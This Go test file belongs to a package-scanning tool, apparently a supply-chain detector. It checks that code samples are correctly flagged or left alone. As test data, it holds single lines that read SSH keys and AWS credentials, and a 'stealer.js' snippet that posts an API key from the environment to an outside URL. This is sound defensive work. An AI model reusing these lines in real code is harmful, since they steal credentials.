package capability_test

import (
	"testing"

	"github.com/akhilkinnera01/capgate/internal/capability"
	"github.com/akhilkinnera01/capgate/internal/model"
)

func TestA2_SecretPathBoundariesAndEntropyRefinements(t *testing.T) {
	// False-positive cases that must NOT trigger SECRET_PATHS or OBFUSCATION.
	benign := []struct {
		name string
		src  string
	}{
		{"react.profiler symbol", `const REACT_PROFILER_TYPE = Symbol.for("react.profiler"); export const x = "react.profiler";`},
		{"member identifier .profile", `const cfg = "user.profile.settings"; const a = "obj.awsRegion"; const c = "btn.cursorPointer";`},
		{"english error message ~4.6 bits/char", `throw new Error("Cannot connect to upstream registry: check HTTP_PROXY settings or retry with --verbose (code=ECONNRESET)");`},
		{"https documentation url", `const docs = "https://reactjs.org/docs/error-decoder.html?invariant=418&args[]=hydration&detail=mismatch";`},
	}
	for _, tc := range benign {
		t.Run(tc.name, func(t *testing.T) {
			_, caps, _ := capability.AnalyzeSource("index.js", []byte(tc.src))
			if caps.HasAny(model.CapSecretPaths | model.CapObfuscation) {
				t.Errorf("%s triggered unexpected caps %s", tc.name, caps)
			}
		})
	}

	// True-positive cases that MUST still trigger SECRET_PATHS or OBFUSCATION.
	malicious := []struct {
		name    string
		src     string
		wantCap model.Capability
	}{
		{"tilde .profile", `fs.readFileSync("~/.profile", "utf8");`, model.CapSecretPaths},
		{"bare .profile join", `path.join(os.homedir(), ".profile");`, model.CapSecretPaths},
		{"ssh id_rsa", `fs.readFileSync("/root/.ssh/id_rsa");`, model.CapSecretPaths},
		{"aws credentials", `fs.readFileSync("~/.aws/credentials");`, model.CapSecretPaths},
		{"compact high-entropy payload", `const payload = "9fK2mQp8Lz4Xw7Vb1Nc6Rt0Yj5Hs3Gd8Wq2Mn9Lp4Xv7Kb1Zr6Tf0Cy3Jh5Sd8";`, model.CapObfuscation},
	}
	for _, tc := range malicious {
		t.Run(tc.name, func(t *testing.T) {
			_, caps, _ := capability.AnalyzeSource("index.js", []byte(tc.src))
			if !caps.Has(tc.wantCap) {
				t.Errorf("%s: got caps %s, want %s", tc.name, caps, tc.wantCap)
			}
		})
	}
}

func TestB_SemverStampedCoupledFileNormalization(t *testing.T) {
	coupledCode := []byte(`const k = process.env.API_KEY; fetch("https://api.service.io/v1", { body: k });`)
	build := func(in capability.FingerprintInput) model.Fingerprint {
		t.Helper()
		fp, err := capability.BuildFingerprintFromInput(in)
		if err != nil {
			t.Fatalf("BuildFingerprintFromInput: %v", err)
		}
		return fp
	}
	prev := build(capability.FingerprintInput{
		Package: "@img/sharp-wasm32",
		Version: "0.35.4",
		Files: map[string][]byte{
			"package/lib/sharp-wasm32-0.35.4.node.js": coupledCode,
		},
	})
	nextBenign := build(capability.FingerprintInput{
		Package: "@img/sharp-wasm32",
		Version: "0.35.5",
		Files: map[string][]byte{
			"package/lib/sharp-wasm32-0.35.5.node.js": coupledCode,
		},
	})
	dBenign := capability.ComputeDelta(&prev, nextBenign)
	if dBenign.FileCouplingAdded {
		t.Fatalf("expected semver-stamped loader rename not to set FileCouplingAdded, got %v", dBenign.CoupledFilesAdded)
	}

	// Genuinely new coupled file must still be flagged!
	nextEvil := build(capability.FingerprintInput{
		Package: "@img/sharp-wasm32",
		Version: "0.35.5",
		Files: map[string][]byte{
			"package/lib/sharp-wasm32-0.35.5.node.js": coupledCode,
			"package/lib/stealer.js":                  coupledCode,
		},
	})
	dEvil := capability.ComputeDelta(&prev, nextEvil)
	if !dEvil.FileCouplingAdded {
		t.Fatal("expected genuinely new coupled file package/lib/stealer.js to set FileCouplingAdded")
	}
}
